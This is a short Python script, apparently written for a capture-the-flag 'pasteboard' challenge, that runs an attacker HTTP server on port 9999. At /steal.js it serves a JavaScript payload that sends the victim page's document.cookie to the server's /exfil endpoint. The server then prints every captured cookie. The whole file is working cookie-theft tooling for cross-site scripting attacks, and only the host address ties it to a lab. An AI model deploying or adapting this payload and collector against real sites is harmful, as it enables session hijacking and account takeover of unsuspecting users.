#!/usr/bin/env python3
"""Attacker server for the pasteboard challenge"""

from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

class AttackerHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"[+] GET request: {self.path}")

        # Parse query parameters
        parsed = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(parsed.query)

        if 'cookie' in params:
            print(f"\n[!] CAPTURED COOKIE: {params['cookie'][0]}\n")

        if parsed.path == '/steal.js':
            # Serve malicious JavaScript that steals cookies
            js_payload = """
// Exfiltrate cookies
fetch('http://172.17.0.1:9999/exfil?cookie=' + encodeURIComponent(document.cookie));
"""
            self.send_response(200)
            self.send_header('Content-Type', 'application/javascript')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(js_payload.encode())
        else:
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(b'OK')

    def do_OPTIONS(self):
        # Handle CORS preflight
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()

    def log_message(self, format, *args):
        print(f"[*] {args[0]}")

if __name__ == '__main__':
    server = HTTPServer(('0.0.0.0', 9999), AttackerHandler)
    print("[*] Attacker server running on http://0.0.0.0:9999")
    server.serve_forever()
